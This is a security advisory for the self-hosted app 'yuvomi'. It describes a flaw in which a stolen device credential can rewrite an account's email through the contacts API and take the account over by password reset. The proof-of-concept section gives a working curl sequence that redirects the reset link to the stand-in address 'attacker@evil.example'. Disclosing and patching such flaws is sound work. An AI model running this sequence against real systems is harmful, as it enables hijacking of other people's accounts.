---
title: 'Signed-in device credential changes account email, enabling takeover'
summary: A stolen device credential can change the account's email address, so a password reset goes to the attacker and they get the whole account, admin rights included.
ghsa: GHSA-c596-x46w-6gcp
repo: ulsklyc/yuvomi
severity: high
cvss: CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:H/A:N
score: 8.1
cwes: [CWE-269, CWE-863]
ecosystem: self-hosted
packages:
  - { name: yuvomi, affected: '>= 2.84.0, < 2.89.1', patched: 2.89.1 }
fixes:
  - https://github.com/ulsklyc/yuvomi/pull/2709
credits:
  - { login: NotAFlightRisk, role: reporter }
  - { login: ulsklyc, role: remediation_developer }
timeline:
  - { date: 2026-11-06, event: reported }
  - { date: 2026-11-11, event: patched }
  - { date: 2026-11-12, event: released, note: 2.89.1 }
  - { date: 2026-11-12, event: published }
links:
  - { label: 2.89.1 release notes, url: 'https://github.com/ulsklyc/yuvomi/releases/tag/v2.89.1' }
---

## Summary

A signed-in device credential is meant to be the least-trusted way into an account. SECURITY.md promises that "a stolen credential changes neither password, email nor second factor", and `requireAuth` downgrades an admin to a member on it. A device credential can nonetheless change the primary email of its own linked contact through `PUT /api/v1/contacts/:id`, and that email is where `POST /api/v1/auth/forgot-password` sends the reset link. One stolen device credential is then enough for a password reset, an ordinary session, and the account's real role (admin included).

The confinement that blocks `PATCH /api/v1/auth/me/profile` for a device is the `DEVICE_AUTH_ROUTES` allowlist, enforced by a middleware mounted on the auth router only. The contacts router is mounted separately under `/api/v1`, so the allowlist never sees it. The email-change guard on that route (`mayChangeContactEmails` in `server/services/contact-identity.js`) gates on `fullAccess`, which `contactActorFromRequest` derives from `req.authScopes == null`. A device credential stores no scopes (`issueDeviceCredential` writes no `scopes` column), so `req.authScopes` is null and the device reads as a full-access actor editing its own contact. The guard returns true.

## Proof of concept

An attacker holds a signed-in device credential for a member account (a lost phone, an extracted or backed-up credential, a shared tablet). The account has no second factor, which is the default.

```sh
# 1. Find the attacker's own linked contact id (the row with family_user_id == self).
curl -H "Authorization: Bearer <device-credential>" https://host/api/v1/contacts

# 2. Rewrite the account's primary email via the contacts route (allowed for a device).
curl -X PUT https://host/api/v1/contacts/<own-contact-id> \
  -H "Authorization: Bearer <device-credential>" \
  -H "Content-Type: application/json" \
  -d '{"email":"attacker@evil.example"}'

# 3. Trigger a reset by the account's username; no authentication needed.
curl -X POST https://host/api/v1/auth/forgot-password \
  -H "Content-Type: application/json" \
  -d '{"identifier":"<victim-username>"}'

# 4. The reset link now arrives at attacker@evil.example. Set a new password.
curl -X POST https://host/api/v1/auth/reset-password \
  -H "Content-Type: application/json" \
  -d '{"token":"<token-from-mail>","password":"<new-password>"}'

# 5. Log in with the username and the new password -> a full session with the account's real role.
```

`resolveUser` resolves the username to the account, and `issueResetMail` sends the link to `memberEmail(userId)`, which reads `contacts.email` for the linked contact, the value changed in step 2.

## Impact

A device credential is the credential most likely to be lost or extracted, and it is deliberately the weakest one. This turns a single stolen device credential into full account takeover, and into household administration when the underlying account is an admin, which is the exact outcome the device confinement is written to prevent. The reset ends the owner's devices, but only after the attacker holds a password and a session.

Preconditions are all default: the account has no second factor, password login is enabled, mail is configured, `BASE_URL` is set, and the member has the default write access to Contacts.

## Patches

Fixed in 2.89.1 (#2709). A signed-in device is refused on the email addresses of a contact that belongs to an account, like a module-scoped token: `PUT /api/v1/contacts/:id` answers `403` with `contact_email_protected`, on the person's own contact too. The other fields of the contact stay editable from a device, and a browser session or a full-access token changes the addresses as before. Device credentials exist since 2.84.0; earlier versions are not affected.

## Workarounds

None by configuration. Update to 2.89.1. Until then, a lost or shared device can be signed out under Settings, which ends its credential.
